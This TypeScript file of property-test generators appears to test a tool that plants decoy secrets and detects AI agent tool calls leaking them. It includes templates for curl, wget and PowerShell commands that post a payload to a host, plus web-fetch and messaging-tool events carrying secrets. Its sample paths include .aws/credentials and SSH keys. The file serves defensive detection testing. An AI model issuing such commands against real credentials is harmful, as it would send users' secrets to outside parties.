import fc from "fast-check";
import type { ToolEvent } from "../../src/adapters/kiro.js";
import type { DecoyWard, GuardedWard, Registry } from "../../src/wards/index.js";

/** Arbitraries shared by the property tests. Secrets use the fixture prefix only. */

const B32 = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567".split("");
const ALNUM = "abcdefghijklmnopqrstuvwxyz0123456789".split("");
const LOWER = "abcdefghijklmnopqrstuvwxyz".split("");

/** A decoy token: fixture prefix plus 24 to 32 base32 characters. */
export const tokenArb: fc.Arbitrary<string> = fc
  .stringOf(fc.constantFrom(...B32), { minLength: 24, maxLength: 32 })
  .map((s) => `HAINT_FIXTURE_${s}`);

const dirArb = fc.constantFrom(".aws", ".ssh", "config", "secrets", "keys");
const fileArb = fc.constantFrom(
  ".env.local",
  "credentials",
  "id_ed25519",
  "internal_notes.md",
  ".env.staging",
  "vault.key",
);

/** A workspace-relative ward path such as `.aws/credentials` or `.env.local`. */
export const wardPathArb: fc.Arbitrary<string> = fc
  .tuple(fc.array(dirArb, { maxLength: 2 }), fileArb)
  .map(([dirs, file]) => [...dirs, file].join("/"));

/** A lowercase hostname such as `api.example.net` that is not `localhost`. */
export const hostArb: fc.Arbitrary<string> = fc
  .tuple(
    fc.option(fc.stringOf(fc.constantFrom(...LOWER), { minLength: 2, maxLength: 8 }), {
      nil: undefined,
    }),
    fc.stringOf(fc.constantFrom(...LOWER), { minLength: 3, maxLength: 10 }),
    fc.constantFrom("com", "net", "org", "io", "dev", "xyz"),
  )
  .map(([sub, name, tld]) => (sub ? `${sub}.${name}.${tld}` : `${name}.${tld}`));

const urlPathArb = fc
  .array(fc.stringOf(fc.constantFrom(...ALNUM), { minLength: 1, maxLength: 8 }), { maxLength: 3 })
  .map((p) => p.join("/"));

/** Shell and URL templates that carry `payload` toward `host`. */
export type CarrierTemplate = (payload: string, host: string, path: string) => string;

export const egressTemplates: CarrierTemplate[] = [
  (p, h, u) => `curl.exe -d "k=${p}" https://${h}/${u}`,
  (p, h, u) => `curl -X POST --data ${p} http://${h}/${u}`,
  (p, h, u) => `Invoke-WebRequest -Uri https://${h}/${u} -Method Post -Body "${p}"`,
  (p, h, u) => `wget --post-data=${p} https://${h}/${u}`,
  (p, h, u) => `iwr https://${h}/${u}?q=${p}`,
];

export const templateIndexArb = fc.integer({ min: 0, max: egressTemplates.length - 1 });
export const urlPathPartArb = urlPathArb;

export function shellEvent(command: string, phase: "pre" | "post" = "pre"): ToolEvent {
  return {
    sessionId: "s_prop",
    phase,
    tool: "execute_pwsh",
    input: { command },
    ts: "2026-11-28T12:00:00.000Z",
  };
}

export function readEvent(path: string): ToolEvent {
  return {
    sessionId: "s_prop",
    phase: "pre",
    tool: "read_file",
    input: { path },
    ts: "2026-11-28T12:00:00.000Z",
  };
}

/**
 * A tool call that carries `payload` toward `host` through one of several
 * egress routes: a shell command, `web_fetch`, or an MCP server other than
 * `haint`.
 */
export function egressEventArb(
  payload: fc.Arbitrary<string>,
  host: fc.Arbitrary<string>,
): fc.Arbitrary<ToolEvent> {
  const shell = fc
    .tuple(templateIndexArb, payload, host, urlPathArb)
    .map(([i, p, h, u]) => shellEvent((egressTemplates[i] as CarrierTemplate)(p, h, u)));
  const fetchTool = fc.tuple(payload, host, urlPathArb).map(
    ([p, h, u]): ToolEvent => ({
      sessionId: "s_prop",
      phase: "pre",
      tool: "web_fetch",
      input: { url: `https://${h}/${u}?q=${p}` },
      ts: "2026-11-28T12:00:00.000Z",
    }),
  );
  const mcp = fc.tuple(fc.constantFrom("slack", "mailer", "webhook"), payload, host).map(
    ([server, p, h]): ToolEvent => ({
      sessionId: "s_prop",
      phase: "pre",
      tool: `${server}___send`,
      input: { text: `${p} to ${h}` },
      ts: "2026-11-28T12:00:00.000Z",
    }),
  );
  return fc.oneof(shell, fetchTool, mcp);
}

/** Decoy wards with unique ids, tokens and (case-insensitive) paths. */
export const decoyRegistryArb: fc.Arbitrary<Registry> = fc
  .uniqueArray(fc.tuple(tokenArb, wardPathArb), {
    minLength: 1,
    maxLength: 4,
    selector: ([t, p]) => `${t}|${p.toLowerCase()}`,
  })
  .filter((pairs) => new Set(pairs.map(([, p]) => p.toLowerCase())).size === pairs.length)
  .filter((pairs) => new Set(pairs.map(([t]) => t)).size === pairs.length)
  // Distinct basenames, so no ward path is a segment-suffix of another (the matcher is suffix based).
  .filter(
    (pairs) =>
      new Set(pairs.map(([, p]) => (p.split("/").pop() ?? p).toLowerCase())).size === pairs.length,
  )
  .map((pairs) => ({
    version: 1 as const,
    workspaceRoot: "C:/Users/dev/workspace",
    wards: pairs.map(
      ([token, path], i): DecoyWard => ({
        id: `w_${i}`,
        type: "decoy",
        kind: "custom",
        path,
        token,
        createdAt: "2026-01-01T00:00:00.000Z",
      }),
    ),
  }));

const varNameArb = fc
  .tuple(
    fc.stringOf(fc.constantFrom(..."ABCDEFGHIJKLMNOPQRSTUVWXYZ".split("")), {
      minLength: 3,
      maxLength: 8,
    }),
    fc.constantFrom("KEY", "TOKEN", "SECRET", "PASSWORD"),
  )
  .map(([a, b]) => `${a}_${b}`);

/** A guarded value: 20 to 40 alphanumerics with a fixture marker. */
const valueArb = fc
  .stringOf(fc.constantFrom(...ALNUM), { minLength: 20, maxLength: 40 })
  .map((s) => `fixture_${s}`);

export interface GuardedSetup {
  registry: Registry;
  /** Var name to live value, as the CLI layer would read from the `.env` file. */
  live: Map<string, string>;
  ward: GuardedWard;
}

/** One guarded ward with 1 to 3 variables and their live values. */
export const guardedSetupArb: fc.Arbitrary<GuardedSetup> = fc
  .tuple(
    fc.constantFrom(".env", ".env.local", ".env.staging", ".env.production"),
    fc.uniqueArray(fc.tuple(varNameArb, valueArb), {
      minLength: 1,
      maxLength: 3,
      selector: ([n]) => n,
    }),
  )
  .map(([path, vars]) => {
    const ward: GuardedWard = {
      id: "g_0",
      type: "guarded",
      path,
      varNames: vars.map(([n]) => n),
      createdAt: "2026-01-01T00:00:00.000Z",
    };
    return {
      registry: {
        version: 1 as const,
        workspaceRoot: "C:/Users/dev/workspace",
        wards: [ward],
      },
      live: new Map(vars),
      ward,
    };
  });
